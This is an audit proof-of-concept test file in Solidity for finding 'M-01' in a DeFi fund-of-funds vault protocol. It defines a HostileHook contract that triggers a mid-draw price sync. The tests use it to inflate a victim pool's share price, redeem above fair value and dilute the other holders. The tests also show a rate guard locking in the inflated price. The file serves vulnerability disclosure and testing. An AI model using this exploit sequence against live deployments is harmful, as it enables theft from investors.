// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.28;

import {EndToEndFlows} from "test/integration/EndToEnd.t.sol";

import {D18, d18} from "src/misc/types/D18.sol";
import {CastLib} from "src/misc/libraries/CastLib.sol";

import {PoolId} from "src/core/types/PoolId.sol";
import {AssetId} from "src/core/types/AssetId.sol";
import {RequestId} from "src/core/types/RequestId.sol";
import {ShareClassId} from "src/core/types/ShareClassId.sol";
import {IHub} from "src/core/hub/interfaces/IHub.sol";
import {IHubRegistry} from "src/core/hub/interfaces/IHubRegistry.sol";
import {ISnapshotHook} from "src/core/hub/interfaces/ISnapshotHook.sol";
import {ManagerKind, VaultUpdateKind} from "src/core/messaging/libraries/MessageLib.sol";
import {IHubRequestManager} from "src/core/hub/interfaces/IHubRequestManager.sol";

import {NAVManager} from "src/hooks/accounting/NAVManager.sol";
import {INAVManager} from "src/hooks/accounting/interfaces/INAVManager.sol";
import {SimplePriceManager} from "src/hooks/accounting/SimplePriceManager.sol";
import {QueueManager} from "src/managers/spoke/QueueManager.sol";

import {VaultLiquidityRoute} from "src/vaults/liquidity/VaultLiquidityRoute.sol";
import {IVaultLiquidityRoute} from "src/vaults/liquidity/interfaces/IVaultLiquidityRoute.sol";
import {FeeRequestManager} from "src/vaults/hub/FeeRequestManager.sol";
import {IAsyncVault, VaultPlugins} from "src/vaults/interfaces/IAsyncVault.sol";
import {
    IInstantPolicy,
    ILiquidityRoute,
    IReserveInstantPolicy
} from "src/vaults/policies/interfaces/IVaultPlugins.sol";

import {Fulfillment, OrderBookAction} from "src/vaults/hub/interfaces/IOrderBook.sol";
import {IStdHubPolicy} from "src/policies/hub/interfaces/IStdHubPolicy.sol";
import {StdHubPolicy, StdHubPolicyFactory} from "src/policies/hub/StdHubPolicy.sol";

import {IShareTokenRegistrar} from "src/token/interfaces/IShareTokenRegistrar.sol";
import {IRoleHook, RoleCheck} from "src/token/interfaces/IRoleHook.sol";
import {ITransferHook, HookData} from "src/token/interfaces/ITransferHook.sol";
import {IShareToken} from "src/token/interfaces/IShareToken.sol";

import {USD_ID} from "src/deployment/Currencies.sol";

/// @dev Share-token hook of pool R (two hops from the victim P). Fully permissive, but once armed it calls the
///      permissionless QueueManager.sync for P from `onRoles`, i.e. while R's vault is being drawn by the honest
///      middle pool Q, which in turn is being drawn by P. R is never listed by P, never consents to P and cannot
///      be vetoed by P: R lives two hops down P's route graph.
contract HostileHook is IRoleHook, ITransferHook {
    QueueManager public qm;
    PoolId public victimPool;
    ShareClassId public victimSc;
    AssetId[] internal ids;
    bool public armed;

    function arm(QueueManager qm_, PoolId p, ShareClassId sc, AssetId[] memory ids_) external {
        qm = qm_;
        victimPool = p;
        victimSc = sc;
        delete ids;
        for (uint256 i; i < ids_.length; i++) {
            ids.push(ids_[i]);
        }
        armed = true;
    }

    function onRoles(address, RoleCheck[] calldata) external returns (bytes4) {
        if (armed) {
            armed = false;
            qm.sync(victimPool, victimSc, ids, address(this));
        }
        return IRoleHook.onRoles.selector;
    }

    function checkRoles(address, RoleCheck[] calldata) external pure returns (bool) {
        return true;
    }

    function maxAllowed(address, RoleCheck[] calldata) external pure returns (uint256, uint256) {
        return (type(uint256).max, type(uint256).max);
    }

    function onERC20Transfer(address, address, uint256, HookData calldata) external pure returns (bytes4) {
        return ITransferHook.onERC20Transfer.selector;
    }

    function onERC20AuthTransfer(address, address, address, uint256, HookData calldata) external pure returns (bytes4) {
        return ITransferHook.onERC20AuthTransfer.selector;
    }

    function checkERC20Transfer(address, address, uint256, HookData calldata) external pure returns (bool) {
        return true;
    }

    function updateRestriction(address, bytes memory) external {}

    function supportsInterface(bytes4) external pure returns (bool) {
        return true;
    }

    receive() external payable {}
}

/// @title  M-01 PoC: route draw is booked as cash before later underlyings release their shares
/// @notice A multi-underlying route draw is booked as cash up front (`spoke.noteDeposit` in
///         `Vault._provideFromRoute`) before `VaultLiquidityRoute.provide` releases the later underlyings. While an
///         earlier underlying runs, the routing pool's books carry the whole cash note but only the shares released
///         so far, so a `QueueManager.sync` fired from inside that underlying publishes an inflated share price for
///         the routing pool P.
///
///         Topology (two hops, so P never chose the attacker): P routes [q1, u2].
///         q1 is pool Q's vault, itself a fund of funds that routes into r1 (pool R). R is the attacker. P never
///         lists R, never consents to it and cannot veto it. When P draws q1, Q draws r1, and R's share-token hook
///         fires `QueueManager.sync(P, ...)` mid-draw.
///
///         Four tests: (a) the two-hop inflation with an honest-then-swapped hook; (b) instant-lane realization
///         after an in-policy `notifySharePrice`; (c) realized loss through a routine `FeeRequestManager.fulfill`;
///         (d) under onchainAccounting + a share-price rate guard, the corrective sync is refused.
/// @dev    `M01Setup` holds the topology and helpers; Invariant.t.sol reuses it.
abstract contract M01Setup is EndToEndFlows {
    using CastLib for *;

    PoolId rPool;
    ShareClassId rSc;
    PoolId qPool;
    ShareClassId qSc;
    PoolId topPool;
    ShareClassId topSc;

    VaultLiquidityRoute vaultRoute;
    NAVManager navManager;
    SimplePriceManager spm;
    HostileHook hostile;
    StdHubPolicy policy;

    IAsyncVault r1; // pool R (attacker), two hops down
    IAsyncVault q1; // pool Q (honest fund of funds, routes [r1]) - P's direct underlying
    IAsyncVault u2; // POOL_A (honest) - P's other direct underlying
    IAsyncVault topVault; // pool P, routes [q1, u2]
    AssetId q1Id;
    AssetId u2Id;
    AssetId r1Id;

    uint128 constant POS_Q = 300e6; // P's position in q1
    uint128 constant POS_U2 = 1500e6; // P's position in u2
    uint128 constant Q_INTO_R = 290e6; // Q deploys this much of its cash into r1, keeps 10

    //----------------------------------------------------------------------------------------------
    // Pool / vault wiring
    //----------------------------------------------------------------------------------------------

    function _newPool(uint48 index, string memory name) internal returns (PoolId poolId, ShareClassId scId) {
        poolId = h.hubRegistry.poolId(CENTRIFUGE_ID_A, index);
        scId = h.shareClassManager.previewNextShareClassId(poolId);
        vm.startPrank(address(h.protocolGuardian.safe()));
        h.opsGuardian.createPool(poolId, FM, USD_ID);
        vm.stopPrank();
        vm.startPrank(FM);
        h.hub.addShareClass(poolId, name, name, bytes32(bytes8(poolId.raw())));
        h.hub.notifyPool{value: GAS}(poolId, s.centrifugeId, REFUND);
        h.hub.notifyShareClass{value: GAS}(
            poolId, scId, s.centrifugeId, address(s.shareTokenRegistrar).toBytes32(), "", 0, REFUND
        );
        h.hub.updateManager{value: GAS}(poolId, s.centrifugeId, ManagerKind.Spoke, BSM.toBytes32(), true, REFUND);
        h.hub.updateSharePrice(poolId, scId, d18(1, 1), uint64(block.timestamp));
        h.hub.notifySharePrice{value: GAS}(poolId, scId, s.centrifugeId, REFUND);
        h.hub.notifyAssetPrice{value: GAS}(poolId, scId, s.usdcId, REFUND);
        vm.stopPrank();
    }

    function _deployOn(PoolId poolId, ShareClassId scId, address instantPolicy, address route)
        internal
        returns (IAsyncVault vault)
    {
        VaultPlugins memory plugins = _defaultPlugins();
        plugins.instantPolicy = IInstantPolicy(instantPolicy);
        plugins.liquidityRoute = ILiquidityRoute(route);
        bytes memory payload = abi.encode(plugins, uint64(0), uint256(0));
        vault = IAsyncVault(s.vaultFactory.deploy(poolId, scId, address(s.usdc), 0, payload));
        vm.startPrank(FM);
        h.hub.updateVault{value: GAS}(
            poolId, scId, s.usdcId, address(s.vaultFactory).toBytes32(), VaultUpdateKind.DeployAndLink, payload, EXTRA_GAS, REFUND
        );
        h.hub.updateManager{value: GAS}(poolId, s.centrifugeId, ManagerKind.Spoke, address(vault).toBytes32(), true, REFUND);
        vm.stopPrank();
    }

    function _mc(PoolId poolId, address target, bytes memory payload) internal {
        vm.startPrank(FM);
        h.hub.managerCall(poolId, s.centrifugeId, target.toBytes32(), payload, EXTRA_GAS, 0, REFUND);
        vm.stopPrank();
    }

    function _openLane(PoolId poolId, IAsyncVault vault, uint128 maxReserve) internal {
        bytes memory terms = abi.encode(address(0), uint16(0), uint16(0), true, false, false, maxReserve);
        _mc(poolId, address(s.reserveInstantPolicy), abi.encode(IReserveInstantPolicy.ConfigKind.Terms, address(vault), terms));
    }

    function _setHookOn(PoolId poolId, ShareClassId scId, address hook) internal {
        _mc(poolId, address(s.shareTokenRegistrar), abi.encode(uint8(IShareTokenRegistrar.RegistrarCall.SetHook), scId.raw(), hook));
    }

    function _register(address token) internal returns (AssetId id) {
        vm.startPrank(ANY);
        s.spoke.registerAsset{value: GAS}(h.centrifugeId, token, 0, ANY);
        vm.stopPrank();
        id = s.spokeRegistry.assetToId(token, 0);
    }

    function _topPrice() internal view returns (D18 price) {
        (price,) = h.shareClassManager.pricePoolPerShare(topPool, topSc);
    }

    function _build() internal {
        _configurePool(true);
        _configurePrices(d18(1, 1), d18(1, 1));
        vm.startPrank(FM);
        _setHook(s, address(s.freezeOnlyHook));
        vm.stopPrank();
        vaultRoute = deployA.vaultLiquidityRoute();
        navManager = deployA.navManager();
        spm = deployA.simplePriceManager();
        hostile = new HostileHook();

        // Honest u2 in POOL_A.
        u2 = _deployOn(POOL_A, SC_1, address(s.reserveInstantPolicy), address(0));
        _openLane(POOL_A, u2, 100_000e6);

        // Pool R (attacker). r1 runs the shipped freeze-only hook at route-setup time.
        (rPool, rSc) = _newPool(2, "RRR");
        _setHookOn(rPool, rSc, address(s.freezeOnlyHook));
        r1 = _deployOn(rPool, rSc, address(s.reserveInstantPolicy), address(0));
        _openLane(rPool, r1, 100_000e6);

        // Pool Q (honest fund of funds): q1 routes into r1. Shipped hook, shipped policy, shipped route.
        (qPool, qSc) = _newPool(3, "QQQ");
        _setHookOn(qPool, qSc, address(s.freezeOnlyHook));
        q1 = _deployOn(qPool, qSc, address(s.reserveInstantPolicy), address(vaultRoute));
        _openLane(qPool, q1, 100_000e6);
        vm.startPrank(FM);
        h.hub.updateManager{value: GAS}(qPool, s.centrifugeId, ManagerKind.Spoke, address(vaultRoute).toBytes32(), true, REFUND);
        vm.stopPrank();

        // Pool P (victim, fund of funds): topVault routes [q1, u2].
        (topPool, topSc) = _newPool(4, "TOP");
        topVault = _deployOn(topPool, topSc, address(s.reserveInstantPolicy), address(vaultRoute));
        _openLane(topPool, topVault, 100_000e6);
        vm.startPrank(FM);
        h.hub.updateManager{value: GAS}(topPool, s.centrifugeId, ManagerKind.Spoke, address(vaultRoute).toBytes32(), true, REFUND);
        h.hub.updateManager{value: GAS}(topPool, s.centrifugeId, ManagerKind.Spoke, address(s.queueManager).toBytes32(), true, REFUND);
        h.hub.setSnapshotHook(topPool, ISnapshotHook(address(navManager)));
        h.hub.updateHubManager(topPool, address(navManager), true);
        h.hub.updateHubManager(topPool, address(spm), true);
        h.hub.setRequestManager{value: GAS}(topPool, s.centrifugeId, IHubRequestManager(address(h.orderBook)), address(s.vaultRequestRouter).toBytes32(), REFUND);
        h.hub.updateHubManager(topPool, address(h.feeRequestManager), true);
        vm.stopPrank();

        r1Id = _register(r1.share());
        q1Id = _register(q1.share());
        u2Id = _register(u2.share());

        _mc(topPool, address(navManager), abi.encode(uint8(INAVManager.ManagerCall.SetNavHook), address(spm)));
        _mc(topPool, address(navManager), abi.encode(uint8(INAVManager.ManagerCall.SetDefaultValuation), address(h.identityValuation)));
        _mc(topPool, address(navManager), abi.encode(uint8(INAVManager.ManagerCall.InitializeNetwork), s.centrifugeId));
        _mc(topPool, address(navManager), abi.encode(uint8(INAVManager.ManagerCall.InitializeHolding), topSc, s.usdcId));
        _mc(topPool, address(navManager), abi.encode(uint8(INAVManager.ManagerCall.InitializeHolding), topSc, q1Id));
        _mc(topPool, address(navManager), abi.encode(uint8(INAVManager.ManagerCall.InitializeHolding), topSc, u2Id));

        // Q's own route: R consents q1 -> r1; Q lists r1. P is involved in none of this.
        _mc(rPool, address(vaultRoute), abi.encode(IVaultLiquidityRoute.ConfigKind.Consent, address(r1), abi.encode(address(q1), true)));
        address[] memory qRoutes = new address[](1);
        qRoutes[0] = address(r1);
        _mc(qPool, address(vaultRoute), abi.encode(IVaultLiquidityRoute.ConfigKind.Routes, address(q1), abi.encode(qRoutes)));

        // P's routes: [q1, u2], consented by Q and POOL_A.
        _mc(qPool, address(vaultRoute), abi.encode(IVaultLiquidityRoute.ConfigKind.Consent, address(q1), abi.encode(address(topVault), true)));
        _mc(POOL_A, address(vaultRoute), abi.encode(IVaultLiquidityRoute.ConfigKind.Consent, address(u2), abi.encode(address(topVault), true)));
        address[] memory routes = new address[](2);
        routes[0] = address(q1);
        routes[1] = address(u2);
        _mc(topPool, address(vaultRoute), abi.encode(IVaultLiquidityRoute.ConfigKind.Routes, address(topVault), abi.encode(routes)));
    }

    function _syncAll() internal {
        AssetId[] memory all = new AssetId[](3);
        all[0] = s.usdcId;
        all[1] = q1Id;
        all[2] = u2Id;
        s.queueManager.sync(topPool, topSc, all, REFUND);
    }

    function syncAllExt() external {
        _syncAll();
    }

    function _invest(address who, uint128 amt) internal {
        vm.startPrank(ERC20_DEPLOYER);
        s.usdc.mint(who, amt);
        vm.stopPrank();
        vm.startPrank(who);
        s.usdc.approve(address(topVault), amt);
        topVault.deposit(amt, who);
        vm.stopPrank();
    }

    /// @dev P deploys into q1 and u2; Q then deploys most of its new cash into r1 (a normal fund-of-funds book).
    function _deployIntoUnderlyings() internal {
        vm.startPrank(BSM);
        s.spoke.withdraw(topPool, topSc, address(s.usdc), 0, BSM, POS_Q + POS_U2);
        s.usdc.approve(address(q1), POS_Q);
        uint256 shQ = q1.deposit(POS_Q, BSM);
        s.usdc.approve(address(u2), POS_U2);
        uint256 shU = u2.deposit(POS_U2, BSM);
        IShareToken(q1.share()).approve(address(s.spoke), shQ);
        s.spoke.deposit(topPool, topSc, q1.share(), 0, uint128(shQ));
        IShareToken(u2.share()).approve(address(s.spoke), shU);
        s.spoke.deposit(topPool, topSc, u2.share(), 0, uint128(shU));

        // Q's manager invests Q's cash into r1 (a normal fund-of-funds book).
        s.spoke.withdraw(qPool, qSc, address(s.usdc), 0, BSM, Q_INTO_R);
        s.usdc.approve(address(r1), Q_INTO_R);
        uint256 shR = r1.deposit(Q_INTO_R, BSM);
        IShareToken(r1.share()).approve(address(s.spoke), shR);
        s.spoke.deposit(qPool, qSc, r1.share(), 0, uint128(shR));
        vm.stopPrank();
    }

    /// @dev R (never listed by P, never consented to by P) swaps its own share-token hook to the hostile one and
    ///      arms it against P's share class.
    function _armR() internal {
        _setHookOn(rPool, rSc, address(hostile));
        AssetId[] memory ids = new AssetId[](2);
        ids[0] = s.usdcId;
        ids[1] = q1Id;
        hostile.arm(s.queueManager, topPool, topSc, ids);
    }

    function _assertPNeverChoseR() internal view {
        address[] memory pRoutes = vaultRoute.routes(address(topVault));
        assertEq(pRoutes.length, 2, "P lists two routes");
        assertTrue(pRoutes[0] != address(r1) && pRoutes[1] != address(r1), "r1 is not one of P's routes");
        assertFalse(vaultRoute.isConsented(address(r1), address(topVault)), "R never consented P");
        assertEq(IShareToken(q1.share()).hook(), address(s.freezeOnlyHook), "P's direct underlying q1 is fully shipped");
    }

    //----------------------------------------------------------------------------------------------
    // StdHubPolicy wiring (the pool's own hub policy)
    //----------------------------------------------------------------------------------------------

    function _installPolicy(bool onchain, uint128 thresholdPerSecond, uint128 maxDev) internal {
        StdHubPolicyFactory f = new StdHubPolicyFactory(IHub(address(h.hub)), h.multiAdapter, h.shareClassManager);
        policy = StdHubPolicy(
            address(
                f.newHubPolicy(
                    IStdHubPolicy.Config({
                        delay: 1 days,
                        expiry: 7 days,
                        escalation: 7 days,
                        allowlist: new IStdHubPolicy.Entry[](0),
                        navManager: onchain ? address(navManager) : address(0),
                        onchainAccounting: onchain,
                        isRestrictionUpdateInstant: false,
                        thresholdPerSecond: thresholdPerSecond,
                        maxAbsolutePriceDelta: 0,
                        simplePriceManager: onchain ? address(spm) : address(0),
                        bridgingHook: address(0),
                        spokeOracle: address(0),
                        oracleValuation: address(0),
                        orderBook: address(h.orderBook),
                        maxFulfillPriceDeviation: maxDev,
                        maxFeeBps: type(uint128).max,
                        maxRebateBps: type(uint128).max
                    })
                )
            )
        );
        vm.startPrank(FM);
        h.hub.setPolicy(topPool, policy);
        vm.stopPrank();
    }

    function _fillCall(RequestId rid, uint128 fill, D18 ppa, D18 pps) internal view returns (bytes memory) {
        Fulfillment memory f = Fulfillment({
            isDeposit: false,
            scId: topSc,
            assetId: s.usdcId,
            requestId: rid,
            fill: fill,
            net: fill,
            pricePoolPerAsset: ppa,
            pricePoolPerShare: pps,
            extraGasLimit: EXTRA_GAS,
            refund: REFUND
        });
        bytes memory payload = abi.encode(uint8(OrderBookAction.Fulfill), f);
        return abi.encodeCall(
            IHub.managerCall, (topPool, s.centrifugeId, address(h.orderBook).toBytes32(), payload, 0, GAS, REFUND)
        );
    }

}

/// forge-config: default.isolate = true
contract M01_RouteDrawBookedEarlyPoC is M01Setup {
    using CastLib for *;

    //----------------------------------------------------------------------------------------------
    // (a) two-hop inflation with an honest-then-swapped hook; P never chose R
    //----------------------------------------------------------------------------------------------

    function testTwoHopInflationPNeverChoseAttacker() public {
        _build();
        _invest(INVESTOR_A, 2000e6);
        _deployIntoUnderlyings();
        _syncAll();
        assertEq(_topPrice().raw(), 1e18, "par before");
        _assertPNeverChoseR();

        // R was honest (shipped freeze-only hook) when P set its routes; only now does R swap in the hostile hook.
        _armR();
        skip(1);

        // Honest exit of 1000: P has 200 cash, draws 800: 300 from q1 (Q: 10 cash + 290 from r1), 500 from u2.
        vm.prank(INVESTOR_A);
        topVault.withdraw(1000e6, INVESTOR_A);
        assertFalse(hostile.armed(), "R's hook fired the sync from inside the nested draw");

        D18 inflated = _topPrice();
        emit log_named_uint("P hub price published from R's hook (1e18 = par)", inflated.raw());
        // Mid-draw P books: USDC 200+800, q1 0, u2 1500 (take2 = 500 still owed) over 2000 shares -> 1.25.
        assertEq(inflated.raw(), 1.25e18, "P price inflated by the later take (500) / supply (2000)");

        // The real NAV/share never moved: an honest re-sync restores par.
        _syncAll();
        emit log_named_uint("P hub price after an honest re-sync", _topPrice().raw());
        assertEq(_topPrice().raw(), 1e18, "true price is par");
    }

    //----------------------------------------------------------------------------------------------
    // (b) instant-lane realization after an in-policy notifySharePrice, no discretionary manager fill
    //----------------------------------------------------------------------------------------------

    function testInstantLaneRealizationAfterInPolicyNotify() public {
        _build();
        _invest(INVESTOR_A, 2000e6);
        address attacker = makeAddr("attacker");
        _invest(attacker, 200e6);
        _deployIntoUnderlyings(); // 450 USDC stays free in the top escrow
        _syncAll();
        assertEq(_topPrice().raw(), 1e18, "par");
        _assertPNeverChoseR();

        _installPolicy(false, 0, 1e16); // 1% fulfil deviation, off-chain accounting

        _armR();
        skip(1);
        vm.prank(INVESTOR_A);
        topVault.withdraw(1000e6, INVESTOR_A);

        D18 inflated = _topPrice();
        emit log_named_uint("P committed price after the draw (1e18 = par)", inflated.raw());
        assertGt(inflated.raw(), 1.1e18, "inflated committed price");

        // The deviation guard is measured against the inflated committed price: an honest fill at the true price is
        // now out of policy (1 day delay), while a fill at the inflated price is in policy (0 delay).
        RequestId probe = RequestId.wrap(uint256(1));
        assertEq(policy.authorizationDelay(topPool, FM, _fillCall(probe, 50e18, d18(1, 1), d18(1, 1))), 1 days, "true-price fill out of policy");
        assertEq(policy.authorizationDelay(topPool, FM, _fillCall(probe, 50e18, d18(1, 1), inflated)), 0, "inflated fill in policy");

        // The keeper's routine push of committed state is in policy and instant: it pushes the inflated price to
        // the spoke instant lane with no manager fill at all.
        vm.startPrank(FM);
        h.hub.notifySharePrice{value: GAS}(topPool, topSc, s.centrifugeId, REFUND);
        h.hub.notifyAssetPrice{value: GAS}(topPool, topSc, s.usdcId, REFUND);
        vm.stopPrank();

        // The attacker sells its 200 P shares (worth 200 USDC at par) through the instant lane at the inflated price.
        uint256 before = s.usdc.balanceOf(attacker);
        vm.prank(attacker);
        topVault.redeem(200e18, attacker);
        uint256 got = s.usdc.balanceOf(attacker) - before;
        emit log_named_uint("attacker received for 200 shares (USDC 6dp)", got);
        emit log_named_uint("fair at par (USDC 6dp)", 200e6);
        emit log_named_uint("excess over fair (USDC 6dp)", got - 200e6);
        assertGt(got, 220e6, "attacker realized > 10% over fair value with no manager fill");
    }

    //----------------------------------------------------------------------------------------------
    // (c) realized loss through a routine FeeRequestManager.fulfill in the window
    //----------------------------------------------------------------------------------------------

    function testRealizedLossThroughFeeRequestManagerFulfill() public {
        _build();
        _invest(INVESTOR_A, 2000e6);
        address attacker = makeAddr("attacker");
        _invest(attacker, 200e6);
        _deployIntoUnderlyings(); // P keeps 400 cash
        _syncAll();
        assertEq(_topPrice().raw(), 1e18, "par before");
        _assertPNeverChoseR();

        uint128 supplyBefore = h.shareClassManager.issuance(topPool, topSc, s.centrifugeId);
        int128 navBefore = navManager.netAssetValue(topPool, s.centrifugeId);

        // The attacker parks an async redeem of 100 shares; OrderBook auto-approves it on receipt.
        vm.startPrank(attacker);
        uint256 reqId = topVault.requestRedeem(100e18, attacker, attacker);
        vm.stopPrank();

        _armR();
        skip(1);
        vm.prank(INVESTOR_A);
        topVault.withdraw(1200e6, INVESTOR_A); // draws 800: 300 via q1 (nested into r1), 500 via u2

        D18 inflated = _topPrice();
        emit log_named_uint("P hub price in the window", inflated.raw());
        assertGt(inflated.raw(), 1e18, "window is inflated");

        // The manager tops up cash for the redemption and runs a routine fill; FeeRequestManager reads the live price.
        vm.startPrank(ERC20_DEPLOYER);
        s.usdc.mint(BSM, 300e6);
        vm.stopPrank();
        vm.startPrank(BSM);
        s.usdc.approve(address(s.spoke), 300e6);
        s.spoke.deposit(topPool, topSc, address(s.usdc), 0, 300e6);
        vm.stopPrank();
        vm.startPrank(FM);
        FeeRequestManager(address(h.feeRequestManager)).fulfill{value: GAS}(
            topPool, topSc, s.usdcId, RequestId.wrap(reqId), false, 100e18, EXTRA_GAS, REFUND
        );
        vm.stopPrank();

        uint256 balBefore = s.usdc.balanceOf(attacker);
        vm.startPrank(attacker);
        topVault.redeem(100e18, attacker, attacker);
        vm.stopPrank();
        uint256 received = s.usdc.balanceOf(attacker) - balBefore;
        emit log_named_uint("attacker received for 100 shares (USDC 6dp)", received);
        emit log_named_uint("fair at par (USDC 6dp)", 100e6);
        emit log_named_uint("excess extracted (USDC 6dp)", received - 100e6);
        assertGt(received, 100e6, "attacker paid above fair value");

        // A corrective sync restores the hub price; measure the dilution of the holders who stayed.
        _syncAll();
        uint128 supplyAfter = h.shareClassManager.issuance(topPool, topSc, s.centrifugeId);
        int128 navAfter = navManager.netAssetValue(topPool, s.centrifugeId);
        uint256 navPerShareBefore = (uint256(uint128(navBefore)) * 1e6) / supplyBefore;
        // Exclude the manager's 300 USDC top-up (new cash, not holder value; pool currency 18dp, USDC 6dp).
        uint256 navPerShareAfter = ((uint256(uint128(navAfter)) - uint256(300e6) * 1e12) * 1e6) / supplyAfter;
        emit log_named_uint("NAV/share before (1e6 = par)", navPerShareBefore);
        emit log_named_uint("NAV/share after, excl. top-up (1e6 = par)", navPerShareAfter);
        assertLt(navPerShareAfter, navPerShareBefore, "the remaining holders were diluted by the over-paid redeem");
    }

    //----------------------------------------------------------------------------------------------
    // (d) onchainAccounting + rate guard: the corrective sync is refused, locking the inflated price
    //----------------------------------------------------------------------------------------------

    function testRateGuardLocksInflatedPrice() public {
        _build();
        _invest(INVESTOR_A, 2000e6);
        address attacker = makeAddr("attacker");
        _invest(attacker, 200e6);
        _deployIntoUnderlyings();
        _syncAll();
        assertEq(_topPrice().raw(), 1e18, "par before");
        _assertPNeverChoseR();

        _installPolicy(true, 2e12, type(uint128).max); // ~17%/day rate guard, onchain accounting

        // An ordinary sync anchors the guard's baseline (first executed update under this policy).
        _invest(makeAddr("h3"), 1e6);
        _syncAll();
        assertEq(policy.lastPriceUpdate(topPool, topSc), block.timestamp, "anchored");

        skip(23 hours); // spoke prices still fresh (maxAge 1 day)
        _armR();
        skip(1);
        vm.prank(INVESTOR_A);
        topVault.withdraw(900e6, INVESTOR_A);

        D18 inflated = _topPrice();
        emit log_named_uint("P committed price after the draw (1e18 = par)", inflated.raw());
        assertGt(inflated.raw(), 1.05e18, "the inflated move itself passed the rate guard");

        // A corrective sync an hour later is refused by the policy: SimplePriceManager's move back needs an
        // authorization nobody holds, so the whole sync reverts.
        skip(1 hours);
        vm.expectRevert(IHubRegistry.Unauthorized.selector);
        this.syncAllExt();
        assertEq(_topPrice().raw(), inflated.raw(), "price still inflated after the corrective sync was refused");
    }
}
